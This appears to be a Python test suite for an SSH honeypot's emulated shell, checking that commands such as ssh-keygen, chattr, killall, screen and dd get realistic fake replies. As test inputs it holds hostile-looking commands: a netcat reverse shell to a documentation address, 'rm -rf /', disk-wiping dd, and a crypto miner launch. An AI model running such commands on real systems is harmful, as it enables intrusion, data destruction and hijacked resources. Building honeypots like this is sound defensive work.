"""Post-login attacker tools (Honeypot/attacker_tools.py) and the prompt round trip."""

import base64
import hashlib
import os
import sys
import unittest

sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", "Honeypot"))

import state_manager as sm  # noqa: E402
import attacker_tools as at  # noqa: E402

sm._log_unknown_command = lambda *a, **k: None
sm._log_net_request = lambda *a, **k: None


class Shell:
    def __init__(self, user="ubuntu"):
        self.vfs = sm.create_session_vfs()
        self.user = user

    def __call__(self, line):
        return sm.get_response(line, username=self.user, client_ip="10.0.0.5",
                               client_port=50000, vfs=self.vfs)

    def answer(self, text):
        return sm.answer_prompt(self.vfs, text)

    @property
    def status(self):
        return self.vfs.last_status


class Chattr(unittest.TestCase):
    def test_immutable_needs_root(self):
        sh = Shell()
        self.assertEqual(sh("chattr +i ~/.ssh/authorized_keys"),
                         "chattr: Operation not permitted while setting flags on /home/ubuntu/.ssh/authorized_keys")
        self.assertEqual(sh.status, 1)
        self.assertEqual(sh("lsattr /etc/hostname"), "--------------e------- /etc/hostname")

    def test_root_sets_flags(self):
        sh = Shell("root")
        sh("touch /tmp/m; chattr +i /tmp/m")
        self.assertEqual(sh("lsattr /tmp/m"), "----i---------e------- /tmp/m")


class Killall(unittest.TestCase):
    def test_messages(self):
        sh = Shell()
        self.assertEqual(sh("killall xmrig"), "xmrig: no process found")
        sh("sleep 100 &")
        self.assertIn("Terminated", sh("killall sleep"))

    def test_own_sshd_drops_the_session(self):
        sh = Shell()
        out = sh("killall sshd")
        self.assertIn("sshd(376): Operation not permitted", out)
        self.assertTrue(out.endswith(sm.EXIT_SENTINEL))


class SshKeygen(unittest.TestCase):
    def test_noninteractive(self):
        sh = Shell()
        out = sh("ssh-keygen -t ed25519 -N '' -f /tmp/k")
        self.assertIn("Your public key has been saved in /tmp/k.pub", out)
        self.assertIn("+--[ED25519 256]--+", out)
        self.assertIn("+----[SHA256]-----+", out)
        pub = sh("cat /tmp/k.pub").split()
        blob = base64.b64decode(pub[1])
        fp = "SHA256:" + base64.b64encode(hashlib.sha256(blob).digest()).decode().rstrip("=")
        self.assertIn(fp, out)                                   # fingerprint matches the file
        self.assertEqual(sh("ssh-keygen -l -f /tmp/k.pub"), f"256 {fp} ubuntu@ip-172-31-37-204 (ED25519)")
        self.assertIn("-rw------- 1 ubuntu ubuntu", sh("ls -l /tmp/k"))

    def test_prompts(self):
        sh = Shell()
        out = sh("ssh-keygen")
        self.assertTrue(out.endswith("(/home/ubuntu/.ssh/id_rsa): " + sm.LINE_SENTINEL))
        self.assertIn("Overwrite (y/n)? ", sh.answer(""))
        self.assertTrue(sh.answer("y").endswith(sm.PASSWORD_SENTINEL))
        sh.answer("a")
        self.assertIn("Passphrases do not match.  Try again.", sh.answer("b"))
        sh.answer("")
        self.assertIn("+---[RSA 3072]----+", sh.answer(""))

    def test_randomart_is_the_openssh_walk(self):
        art = at.randomart(b"x", "[RSA 3072]").split("\n")
        self.assertEqual(len(art), 11)
        self.assertTrue(all(len(r) == 19 for r in art))
        body = "".join(art[1:-1])
        self.assertEqual(body.count("S"), 1)        # start of the walk
        self.assertEqual(body.count("E"), 1)        # end of the walk


class Sessions(unittest.TestCase):
    def test_screen(self):
        sh = Shell()
        self.assertEqual(sh("screen -ls"), "No Sockets found in /run/screen/S-ubuntu.\n")
        sh("screen -dmS miner ./xmrig")
        self.assertIn(".miner\t(", sh("screen -ls"))
        sh("screen -X -S miner quit")
        self.assertIn("No Sockets", sh("screen -ls"))

    def test_tmux(self):
        sh = Shell()
        self.assertEqual(sh("tmux ls"), "no server running on /tmp/tmux-1000/default")
        sh("tmux new -d -s work 'sleep 99'")
        self.assertTrue(sh("tmux ls").startswith("work: 1 windows (created "))


class Misc(unittest.TestCase):
    def test_dd(self):
        sh = Shell()
        out = sh("dd if=/dev/zero of=/dev/null bs=1M count=1000")
        self.assertTrue(out.startswith("1000+0 records in\n1000+0 records out\n"
                                       "1048576000 bytes (1.0 GB, 1000 MiB) copied, "))
        self.assertEqual(sh("dd if=/dev/nvme0n1 of=/tmp/d"), "dd: failed to open '/dev/nvme0n1': Permission denied")

    def test_fifo_and_base32(self):
        sh = Shell()
        self.assertTrue(sh("mkfifo /tmp/f; ls -l /tmp/f").startswith("prw-r--r--"))
        self.assertEqual(sh("echo hello | base32"), "NBSWY3DPBI======")
        self.assertEqual(sh("echo NBSWY3DPBI====== | base32 -d"), "hello")

    def test_interactive_read(self):
        sh = Shell()
        self.assertEqual(sh("read -p 'Name: ' who"), "Name: " + sm.LINE_SENTINEL)
        sh.answer("eve")
        self.assertEqual(sh("echo $who"), "eve")

    def test_stale_prompt_is_dropped(self):
        sh = Shell()
        sh("read x")
        sh("id")                                   # a new command: nobody waits any more
        self.assertIsNone(sh.answer("late"))


class ReviewFixes(unittest.TestCase):
    """Replies fixed while reviewing the curated commands (2026-11-10)."""

    def test_id_for_other_accounts(self):
        sh = Shell()
        self.assertEqual(sh("id daemon"), "uid=1(daemon) gid=1(daemon) groups=1(daemon)")
        self.assertEqual(sh("id nosuch"), "id: 'nosuch': no such user")
        self.assertEqual(sh("id root"), "uid=0(root) gid=0(root) groups=0(root)")

    def test_rm_root_failsafe(self):
        sh = Shell()
        self.assertEqual(sh("rm -rf /"), "rm: it is dangerous to operate recursively on '/'\n"
                                          "rm: use --no-preserve-root to override this failsafe")
        self.assertEqual(sh.status, 1)

    def test_substitution_errors_reach_the_terminal(self):
        sh = Shell()
        self.assertEqual(sh("echo x$(cat /nope)y"), "cat: /nope: No such file or directory\nxy")
        self.assertEqual(sh("for h in $(cat hosts.txt); do ssh root@$h id; done"),
                         "cat: hosts.txt: No such file or directory")

    def test_tool_errors(self):
        sh = Shell()
        self.assertTrue(sh("nc -e /bin/sh 203.0.113.10 4444").startswith("nc: invalid option -- 'e'\nusage: nc"))
        self.assertEqual(sh("setsid /tmp/kworker"), "setsid: failed to execute /tmp/kworker: No such file or directory")
        self.assertEqual(sh("dd if=/dev/zero of=/dev/nvme0n1 bs=1M"), "dd: failed to open '/dev/nvme0n1': Permission denied")
        self.assertEqual(sh("chattr -ia ~/.ssh/authorized_keys"), "")     # no i/a change: allowed


class CuratedSource(unittest.TestCase):
    def test_curated_lines_are_documentation_addresses_only(self):
        import re
        path = os.path.join(os.path.dirname(__file__), "..", "insight_data", "curated_commands.txt")
        with open(path, encoding="utf-8") as f:
            lines = [ln for ln in f.read().split("\n") if ln.strip() and not ln.startswith("#")]
        self.assertGreater(len(lines), 100)
        for ln in lines:
            for ip in re.findall(r"\b\d{1,3}(?:\.\d{1,3}){3}\b", ln):
                self.assertTrue(ip.startswith(("192.0.2.", "198.51.100.", "203.0.113.")), ln)
            hosts = (re.findall(r"https?://([^/:\s\"']+)", ln)
                     + re.findall(r"\w@([A-Za-z][\w.-]*\.[A-Za-z]+)\b", ln)
                     + re.findall(r"\b([a-z][\w-]*\.[a-z][\w.-]*):\d+", ln))
            for host in hosts:
                if not re.fullmatch(r"[\d.]+", host):
                    self.assertTrue(host.endswith(".example"), (host, ln))


if __name__ == "__main__":
    unittest.main()
